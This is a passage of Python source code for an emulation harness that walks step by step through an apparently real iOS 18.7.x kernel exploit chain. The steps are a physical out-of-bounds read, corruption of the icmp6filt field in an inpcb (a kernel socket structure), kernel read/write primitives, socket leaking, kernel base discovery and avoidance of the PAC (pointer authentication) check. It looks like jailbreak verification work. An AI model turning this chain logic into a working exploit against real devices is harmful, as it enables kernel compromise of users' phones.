            for attempt in range(offsets_per_mapping):
                attempts += 1
                offset = attempt * PAGE_SIZE
                if emu.physical_oob_read(read_buffer, offset, OOB_SIZE):
                    if self.find_and_corrupt_socket(read_buffer, write_buffer, offset):
                        found = True
                        break
            if found:
                break

        if not self.stage("physical OOB -> inpcb located and icmp6filt corrupted",
                          found,
                          f"attempts={attempts} socketPcbIds={len(self.socket_pcb_ids)}"):
            return False

        # the exploit derives the rw inpcb from the list: le_prev - 0x20 must
        # be the *newer* neighbour, i.e. the socket sprayed right after the
        # control socket
        idx = self.control_idx
        expected_rw = emu.inpcbs[idx + 1] if 0 <= idx + 1 < len(emu.inpcbs) else 0
        self.stage("le_prev - 0x20 is the newer list neighbour",
                   expected_rw != 0 and expected_rw == self.rw_socket_pcb,
                   f"control=#{idx} rw={self.rw_socket_pcb:#x} "
                   f"expected={expected_rw:#x}")

        # the primitive has to work on an unrelated address
        probe_addr = emu.heap_base + 0x3000
        emu.kernel.write_u64(probe_addr, 0x1122334455667788)
        got = self.early_kread64(probe_addr)
        self.stage("32 byte kernel read primitive", got == 0x1122334455667788,
                   f"read {got:#x} from {probe_addr:#x}")
        self.early_kwrite64(probe_addr, 0xDEADBEEFCAFEBABE)
        got = struct.unpack("<Q", emu.kread(probe_addr, 8))[0]
        self.stage("32 byte kernel write primitive", got == 0xDEADBEEFCAFEBABE,
                   f"wrote {got:#x} at {probe_addr:#x}")

        # the chain's own next step: read the list_next of the rw pcb
        self.control_socket_pcb = self.early_kread64(self.rw_socket_pcb + OFF_INPCB_LIST_NEXT)
        self.stage("read the next inpcb through the primitive",
                   self.control_socket_pcb != 0,
                   f"controlSocketPcb={self.control_socket_pcb:#x}")

        # the derived control pcb must be the inpcb the marker pointed at
        derived_gencnt = self.early_kread64(self.control_socket_pcb + OFF_INPCB_GENCNT)
        expected_gencnt = (self.socket_pcb_ids[self.control_idx]
                           if 0 <= self.control_idx < len(self.socket_pcb_ids) else 0)
        self.stage("derived control pcb is the inpcb the marker found",
                   derived_gencnt == expected_gencnt,
                   f"derived={derived_gencnt:#x} expected={expected_gencnt:#x}")

        ok = self.leak_sockets_forever()
        self.stage("leak_sockets_forever (so_usecount bump)", ok)

        # kernel base
        pcbinfo = self.early_kread64(self.control_socket_pcb + OFF_INPCB_PCINFO)
        ipi_zone = self.early_kread64(pcbinfo + OFF_INPCBINFO_IPI_ZONE) if pcbinfo else 0
        text_ptr = self.early_kread64(ipi_zone + OFF_KT_ZV_ZV_NAME) if ipi_zone else 0
        base = self.locate_kernel_base(text_ptr) if text_ptr else 0
        self.kernel_base = base
        self.stage("kernel base discovery", base != 0,
                   f"textPtr={text_ptr:#x} kernelBase={base:#x}")

        trap = emu.vm_fault_validate_cs()
        self.stage("18.7.2+ vm_fault_validate_cs() PAC check", trap is None,
                   trap or "no PAC-protected field was touched")

        self.stage("no PAC-protected field was written",
                   not emu.pac_traps,
                   "; ".join(emu.pac_traps) or "clean")

        return all(ok for _, ok, _ in self.stages)

    def _build_heap_pages(self, socket_count: int) -> None:
        """Deprecated - the heap is built by socket_icmp6() itself."""
        raise NotImplementedError


# ---------------------------------------------------------------------------
# driver
# ---------------------------------------------------------------------------

def kernel_header_bytes(kernel_path: Optional[Path]) -> Tuple[int, bytes]:
    """The real Mach-O header of the kernel image, if a kernelcache is given."""
    if kernel_path is None:
        base = 0xFFFFFFF007004000
        header = struct.pack("<II", 0xFEEDFACF, 0x0100000C) + \
            struct.pack("<II", 0x00000002, 0x0000000C)
        return base, header
    from verify_inpcb_offsets import parse_segments
    data = kernel_path.read_bytes()
    segs = [s for s in parse_segments(data) if s["filesize"] > 0]
    segs.sort(key=lambda s: s["vmaddr"])
    seg = segs[0]
    header = data[seg["fileoff"]:seg["fileoff"] + 16]
    return seg["vmaddr"], header


def run_emu(label: str, kernel_path: Optional[Path], socket_count: int,
            search_mappings: int, offsets_per_mapping: int,
            oob_hit: bool, verbose: bool = True, fault: str = "none",
            foreign_oracle: bool = False) -> bool:
    def log(msg: str) -> None:
        if verbose:
            print(msg)

    base, header = kernel_header_bytes(kernel_path)
    pac_trap = True   # 18.7.2 and later carry the vm_fault_validate_cs() check
    emu = OurSwordEmu(label, base, header, pac_trap=pac_trap, oob_hit=oob_hit,
                       fault=fault, foreign_oracle=foreign_oracle)
    chain = Chain(emu, "Dopamine", log)

    print(f"=== {label} ===")
    print(f"[i] kernel base            {base:#x}")
    print(f"[i] mach header            {header.hex()}")
    print(f"[i] magic check            "
          f"{'ok' if struct.unpack_from('<Q', header, 0)[0] == 0x100000CFEEDFACF else 'MISMATCH'}")
    print(f"[i] typeinfo check         "
          f"{'ok' if struct.unpack_from('<Q', header, 8)[0] == 0xC00000002 else 'MISMATCH'}")
    print(f"[i] pac trap (18.7.2+)      {'modelled' if pac_trap else 'absent'}")
    print(f"[i] injected fault         {fault}")

    ok = chain.run(socket_count, search_mappings, offsets_per_mapping)
    print(f"RESULT {label}: {'PASS' if ok else 'FAIL'}")
    print()
    return ok


def main(argv: Optional[List[str]] = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--kernel", type=Path, default=None,
                    help="decompressed kernelcache (for the real Mach-O header)")
    ap.add_argument("--label", default="18.7.8")
    ap.add_argument("--sockets", type=int, default=64,
                    help="sockets sprayed per attempt")
    ap.add_argument("--mappings", type=int, default=2,
                    help="search mappings")
    ap.add_argument("--offsets", type=int, default=64,
                    help="seeking offsets per mapping")
    ap.add_argument("--no-oob", action="store_true",
                    help="model a device where the physical window never hits")
    ap.add_argument("--fault", default="none",
                    choices=("none", "list", "gencnt", "pac", "neighbour"),
                    help="inject a fault to check that the harness detects it")
    ap.add_argument("--foreign-oracle", action="store_true",
                    help="plant another process' inpcb and name in front of ours")
    args = ap.parse_args(argv)

    ok = run_emu(args.label, args.kernel, args.sockets, args.mappings,
                 args.offsets, not args.no_oob, fault=args.fault,
                 foreign_oracle=args.foreign_oracle)
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
